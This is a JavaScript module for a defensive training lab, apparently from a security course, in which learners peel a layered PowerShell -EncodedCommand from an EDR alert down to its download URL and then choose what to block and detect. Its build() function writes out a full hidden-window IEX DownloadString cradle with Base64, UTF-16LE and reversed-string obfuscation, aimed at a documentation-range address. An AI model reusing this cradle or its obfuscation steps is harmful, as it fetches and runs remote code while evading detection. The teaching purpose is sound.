// "Peel the payload" (29 Nov; course week 12, payload obfuscation). An EDR alert shows PowerShell started by a scheduled
// task with a long -EncodedCommand. Peel it one layer at a time, choosing the right operation each time (as you would in
// CyberChef): From Base64, decode UTF-16LE, From Base64 again, decode UTF-8, then reverse the hidden string, until the
// download address is in plain sight. Then pick what to block and what to detect. The layers are drawn as an onion
// that loses a ring with each step. Defender's view; the address is a documentation range and nothing here runs.
// Pure rules (build, apply, judge) are tested in tests/peel.test.mjs; mount() draws.

import { hintLadder } from "./hints.js";
const esc = s => String(s ?? "").replace(/[&<>"']/g, c => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

export const URL_FOUND = "http://203.0.113.45/cdn/wupd.ps1";
export const reverse = s => [...s].reverse().join("");
const b64 = bytes => btoa(String.fromCharCode(...bytes));
const utf16le = text => { const out = []; for (const ch of text) { const c = ch.charCodeAt(0); out.push(c & 255, c >> 8); } return out; };
const utf8 = text => [...new TextEncoder().encode(text)];

// The payload, built from the inside out, so the layers can't drift apart.
export function build() {
  const inner = `$u = '${reverse(URL_FOUND)}'\nIEX (New-Object Net.WebClient).DownloadString(-join $u[-1..-$u.Length])`;
  const middle = `IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${b64(utf8(inner))}')))`;
  const outer = `"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -WindowStyle Hidden -EncodedCommand ${b64(utf16le(middle))}`;
  return { outer, middle, inner };
}

// The value being worked on: text, or bytes (after From Base64). stage counts layers peeled (0 to 5).
export const OPS = [
  ["b64", "From Base64"], ["utf16", "Decode as UTF-16LE"], ["utf8", "Decode as UTF-8"], ["rev", "Reverse the quoted string"],
];
export const start = () => ({ value: { kind: "text", data: build().outer }, stage: 0, trail: [] });

// The longest run of Base64 characters (20 or more) in a piece of text, as CyberChef's "From Base64" would need it.
const blob = text => (String(text).match(/[A-Za-z0-9+/]{20,}={0,2}/g) || []).sort((a, b) => b.length - a.length)[0] || null;
const STAGE = ["outer", "b16", "middle", "b8", "inner", "url"];
const NEXT = { outer: ["b64", "b16"], b16: ["utf16", "middle"], middle: ["b64", "b8"], b8: ["utf8", "inner"], inner: ["rev", "url"] };

// Apply one operation. Returns { state, ok, note }: ok when it peels the next layer; otherwise the state is unchanged
// and note says what went wrong in plain words.
export function apply(state, op) {
  const here = STAGE[state.stage], v = state.value;
  if (here === "url") return { state, ok: false, note: "There's nothing left to peel: that's the address it downloads from." };
  const [want, to] = NEXT[here];
  if (op !== want) {
    const why = {
      b64: v.kind === "bytes" ? "These are already bytes. Base64 turns text into bytes; now they need reading as text." : "There's no Base64 left in this text to decode.",
      utf16: v.kind === "text" ? "That's text already. Decoding only applies to bytes, after From Base64." : "UTF-16LE would read these bytes in pairs, but they aren't pairs: there are no zero bytes between the letters. Try UTF-8.",
      utf8: v.kind === "text" ? "That's text already. Decoding only applies to bytes, after From Base64." : "UTF-8 reads one byte per letter, so you'd get a zero byte (shown ·) between every letter. These bytes come in pairs: UTF-16LE.",
      rev: v.kind === "bytes" ? "Bytes first need reading as text." : "Reversing helps once you can see a string that reads backwards. Peel the Base64 first.",
    }[op];
    return { state, ok: false, note: why };
  }
  const b = build();
  const value = to === "b16" ? { kind: "bytes", data: [...atob(blob(v.data))].map(c => c.charCodeAt(0)) }
    : to === "middle" ? { kind: "text", data: b.middle }
    : to === "b8" ? { kind: "bytes", data: [...atob(blob(v.data))].map(c => c.charCodeAt(0)) }
    : to === "inner" ? { kind: "text", data: b.inner }
    : { kind: "text", data: URL_FOUND };
  return { state: { value, stage: state.stage + 1, trail: [...state.trail, op] }, ok: true, note: null };
}
// Bytes as readable text with a dot for each zero byte (how they look before decoding), and the first few as hex.
export const asText = bytes => bytes.map(c => c === 0 ? "·" : c >= 32 && c < 127 ? String.fromCharCode(c) : "·").join("");
export const asHex = (bytes, n = 16) => bytes.slice(0, n).map(c => c.toString(16).padStart(2, "0")).join(" ");

// What to do with what you found. right: block or detect it; the others are notes on why not.
export const ACTIONS = [
  { id: "ip", text: "Block 203.0.113.45 at the firewall and web proxy", right: true, note: "The server the payload comes from: blocking it stops this download on every machine." },
  { id: "url", text: "Search proxy logs for /cdn/wupd.ps1 to find other machines", right: true, note: "Any other machine that fetched it has the same infection." },
  { id: "rule", text: "Alert on scheduled tasks that start powershell.exe with -EncodedCommand", right: true, note: "That catches the next one too, whatever its Base64 says." },
  { id: "b64", text: "Block this exact Base64 string", right: false, note: "Change one letter of the script and the Base64 is completely different. It's the weakest indicator there is." },
  { id: "ps", text: "Block powershell.exe on every computer", right: false, note: "Windows and your admins rely on PowerShell. Constrained Language Mode, script block logging and allow-listing control it without breaking everything." },
];

export function judge(state, picks) {
  const chosen = new Set(picks);
  return {
    first: state.stage >= 2,
    second: state.stage >= 4,
    url: state.stage >= 5,
    act: state.stage >= 5 && ACTIONS.every(a => chosen.has(a.id) === a.right),
  };
}

// The guided route (30 Nov): the next operation at each stage. "Do this step for me" points at that button (the learner
// presses it), and on the last objective ticks the right actions and leaves Check to them. Pure; tested.
export const nextOp = state => (NEXT[STAGE[state.stage]] || [])[0] || null;
export const RIGHT_ACTIONS = ACTIONS.filter(a => a.right).map(a => a.id);
const RINGS = ["Command line", "Base64", "PowerShell", "Base64", "PowerShell", "The address"];
export function mount(root, lab, { solved = [], onPart = () => {}, onComplete = () => {}, backHref = "#missions", backLabel = "Practise" } = {}) {
  const done = new Set(solved);
  let s = start(), picks = [], finished = lab.tasks.every(t => done.has(t.id)), note = null;
  const history = [];
  root.innerHTML = `<div class="pl-lab">
    <div class="view-head"><a class="link-btn" href="${esc(backHref)}">← ${esc(backLabel)}</a>
      <div class="eyebrow">Experiment · ${esc(lab.track)} · ${lab.minutes} min</div><h1>${esc(lab.title)}</h1><p>${esc(lab.intro)}</p></div>
    <section class="panel" aria-labelledby="pl-h"><h2 id="pl-h">The alert</h2>
      <p class="pl-alert"><b>EDR · High</b> Scheduled task <span class="mono">\\Microsoft\\Windows\\UpdateCheck</span> on <span class="mono">HR-LT-07</span> started PowerShell with a hidden window and an encoded command.</p>
      <div class="pl-grid">
        <svg class="pl-onion" viewBox="0 0 220 220" role="img" aria-label="Layers left to peel" id="pl-onion"></svg>
        <div class="pl-work">
          <div class="pl-now"><div class="pl-now-h"><b id="pl-what"></b><span class="mono" id="pl-hex"></span></div><pre class="pl-val" id="pl-val" tabindex="0"></pre></div>
          <div class="pl-ops" role="group" aria-label="Operations">${OPS.map(([id, label]) => `<button type="button" class="btn ghost" data-op="${id}">${esc(label)}</button>`).join("")}<button type="button" class="link-btn" id="pl-undo">Back a step</button></div>
          <p class="pl-note" id="pl-note" aria-live="polite"></p>
          <p class="pl-trail" id="pl-trail"></p>
        </div>
      </div>
    </section>
    <section class="panel" id="pl-act" hidden aria-labelledby="pl-act-h"><h2 id="pl-act-h">What do you do with it?</h2>
      <p class="muted">Choose every action worth taking, then check.</p>
      <ul class="pl-acts">${ACTIONS.map(a => `<li><label><input type="checkbox" value="${a.id}"> ${esc(a.text)}</label><small data-note="${a.id}" hidden></small></li>`).join("")}</ul>
      <button type="button" class="btn brand" id="pl-check">Check</button>
    </section>
    <section class="panel"><div class="panel-title"><h2>Objectives</h2><span class="mono" id="pl-n"></span></div><ol class="sq-tasks" id="pl-tasks"></ol></section>
    <details class="tbl simplification"><summary>How this differs from a real investigation</summary><p>${esc(lab.simplification)}</p></details>
  </div>`;
  const $ = q => root.querySelector(q);
  const drawOnion = (peeling = false) => {
    const left = RINGS.length - s.stage;
    $("#pl-onion").innerHTML = RINGS.map((label, i) => {
      const r = 100 - i * 16, gone = i < s.stage, cur = i === s.stage;
      return `<g class="pl-ring${gone ? " gone" : ""}${cur ? " cur" : ""}${peeling && i === s.stage - 1 ? " peel" : ""}"><circle cx="110" cy="110" r="${r}"/>${cur ? `<text x="110" y="${i === RINGS.length - 1 ? 114 : 110 - r + 14}">${label}</text>` : ""}</g>`;
    }).join("");
    $("#pl-onion").setAttribute("aria-label", `${left} layer${left === 1 ? "" : "s"} left; now: ${RINGS[s.stage]}`);
  };
  const draw = (peeled = false) => {
    const v = s.value;
    $("#pl-what").textContent = v.kind === "bytes" ? `Bytes (${v.data.length})` : s.stage === 5 ? "Found it" : `Text: ${RINGS[s.stage]}`;
    $("#pl-hex").textContent = v.kind === "bytes" ? asHex(v.data) + " …" : "";
    $("#pl-val").textContent = v.kind === "bytes" ? asText(v.data) : v.data;
    $("#pl-val").classList.toggle("found", s.stage === 5);
    $("#pl-note").textContent = note || "";
    $("#pl-note").className = `pl-note ${note ? "bad" : ""}`;
    $("#pl-trail").innerHTML = s.trail.length ? `<span class="muted">Recipe so far:</span> ${s.trail.map(op => `<b>${esc(OPS.find(o => o[0] === op)[1])}</b>`).join(' <span aria-hidden="true">→</span> ')}` : "";
    $("#pl-undo").hidden = !history.length;
    $("#pl-act").hidden = s.stage < 5;
    drawOnion(peeled);
  };
  const act = id => {
    if (id === "act") {
      if (s.stage < 5) return;
      root.querySelectorAll(".pl-acts input").forEach(i => { i.checked = RIGHT_ACTIONS.includes(i.value); });
      $("#pl-check").focus(); note = null; $("#pl-note").textContent = "The three actions worth taking are ticked. Press Check to see why each one counts.";
      return;
    }
    const op = nextOp(s); if (!op) return;
    root.querySelectorAll(".pl-next").forEach(n => n.classList.remove("pl-next"));
    const b = root.querySelector(`[data-op="${op}"]`); b.classList.add("pl-next"); b.focus();
    $("#pl-note").textContent = `Next: ${OPS.find(o => o[0] === op)[1]}. Press it to peel this layer.`; $("#pl-note").className = "pl-note";
  };
  const ladder = hintLadder(root, () => drawTasks(), act);  // Hint, More help, Show me the answer, Do this step for me (labs/hints.js)
  const drawTasks = () => {
    const got = judge(s, picks);
    lab.tasks.forEach(t => { if (got[t.id] && !done.has(t.id)) { done.add(t.id); onPart(t.id); } });
    $("#pl-tasks").innerHTML = lab.tasks.map(t => `<li class="${done.has(t.id) ? "got" : ""}">${done.has(t.id) ? "✓ " : ""}${esc(t.text)}${done.has(t.id) ? `<span class="vl-why">${esc(t.why)}</span>` : ladder(t)}</li>`).join("");
    $("#pl-n").textContent = `${done.size}/${lab.tasks.length}`;
    if (!finished && lab.tasks.every(t => done.has(t.id))) { finished = true; onComplete(); globalThis.PN_patch?.("Four layers, one address. Block the address, detect the trick.", 5000); }
  };
  root.addEventListener("click", e => {
    const b = e.target.closest("[data-op]");
    if (b) { root.querySelectorAll(".pl-next").forEach(n => n.classList.remove("pl-next")); const r = apply(s, b.dataset.op); if (r.ok) { history.push(s); s = r.state; note = null; draw(true); drawTasks(); } else { note = r.note; draw(); } return; }
    if (e.target.closest("#pl-undo") && history.length) { s = history.pop(); note = null; draw(); return; }
    if (e.target.closest("#pl-check")) {
      picks = [...root.querySelectorAll(".pl-acts input:checked")].map(i => i.value);
      ACTIONS.forEach(a => { const el = root.querySelector(`[data-note="${a.id}"]`), on = picks.includes(a.id), wrong = on !== a.right; el.hidden = !(on || wrong); el.textContent = a.note; el.className = wrong ? "bad" : "good"; });
      drawTasks();
    }
  });
  draw(); drawTasks();
}
